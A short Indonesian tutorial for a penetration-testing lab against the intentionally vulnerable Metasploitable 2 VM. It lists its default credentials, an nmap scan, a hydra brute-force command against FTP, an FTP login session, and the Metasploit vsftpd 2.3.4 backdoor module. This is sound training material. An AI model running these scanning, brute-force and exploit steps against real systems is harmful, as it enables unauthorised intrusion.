Metasploitable 2 adalah mesin virtual/os yang dibuat untuk mempelajari cara melakukan pengujian penetrasi dan alat pengujian untuk keamanan siber, karena metasploitable memiliki beberapa kerentanan.

### Cara Buka File VMDK di Virtual Box https://www.makeuseof.com/how-open-vmdk-file-virtualbox-vmware-workstation/

### Download Metasploitable 2 http://sourceforge.net/projects/metasploitable/files/Metasploitable2/metasploitable-linux-2.0.0.zip/download

***

### Persiapan

1. Virtual Box 
2. Metasploitable untuk korbannya
3. Parrotsec untuk penyerangnnya

login default untuk metasploitable >  **msfadmin:msfadmin**

***

### Scanning

nmap -Pn -sV (ip korban)

***

### Exploitasi Port 21 - FTP - vsftpd 2.3.4

**hydra -L user.txt -P pass.txt (ip korban) ftp**

C:\Users\User>ftp 192.168.100.39
Connected to 192.168.100.39.
220 (vsFTPd 2.3.4)
200 Always in UTF8 mode.
User (192.168.100.39:(none)): msfadmin
331 Please specify the password.
Password:
230 Login successful.

**Menggunakan exploit dari metasploit exploit/unix/ftp/vsftpd_234_backdoor**